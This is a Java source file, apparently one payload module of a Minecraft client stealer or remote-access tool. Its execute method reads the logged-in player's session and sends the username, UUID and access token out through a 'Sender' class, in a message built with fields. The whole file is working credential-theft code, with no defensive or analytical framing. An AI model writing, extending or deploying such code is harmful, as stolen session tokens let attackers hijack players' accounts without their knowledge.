package botutil.payload.impl;

import botutil.payload.Payload;
import botutil.payload.Sender;
import botutil.util.Message;
import net.minecraft.client.MinecraftClient;

import java.util.UUID;

public final class Session implements Payload
{
    @Override
    public void execute() throws Exception
    {
        net.minecraft.client.session.Session session = MinecraftClient.getInstance().getSession();
        if (session == null) return;

        UUID uuid = session.getUuidOrNull();

        Sender.send(new Message.Builder("Session")
            .addField("Name", session.getUsername(), true)
            .addField("UUID", uuid != null ? uuid.toString() : "unknown", true)
            .addField("Token", session.getAccessToken(), false)
            .build());
    }
}
